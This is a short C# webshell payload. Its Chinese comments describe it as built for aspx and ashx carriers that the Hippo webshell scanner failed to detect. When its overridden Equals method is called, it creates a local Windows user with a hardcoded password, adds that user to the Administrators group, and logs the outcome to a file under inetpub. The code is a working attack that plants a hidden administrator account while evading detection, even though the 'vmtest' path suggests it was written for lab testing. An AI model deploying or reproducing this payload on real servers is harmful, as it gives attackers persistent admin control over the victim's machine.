using System;

// 河马未检出载体专用建号载荷：s9(反射版 aspx) / s10(ashx)
// 全局命名空间 U + override Equals；建 t_ks_ashx 并入 Administrators
// 结果写 vmtest\aspx_ks10_result.txt 便于独立取证
public class U
{
    public override bool Equals(object o)
    {
        string result = "";
        try
        {
            var de = new System.DirectoryServices.DirectoryEntry("WinNT://.,computer");
            var nu = de.Children.Add("t_ks_ashx", "user");
            nu.Invoke("SetPassword", "Test1234!");
            nu.CommitChanges();
            result += "USER-CREATED ";
            var grp = new System.DirectoryServices.DirectoryEntry("WinNT://./Administrators,group");
            grp.Invoke("Add", new object[] { "WinNT://" + Environment.MachineName + "/t_ks_ashx,user" });
            grp.CommitChanges();
            result += "GROUP-ADDED";
        }
        catch (Exception ex)
        {
            result += "ERR: " + ex.Message;
        }
        try { System.IO.File.WriteAllText(@"C:\inetpub\wwwroot\vmtest\aspx_ks10_result.txt", result); } catch { }
        return true;
    }
}
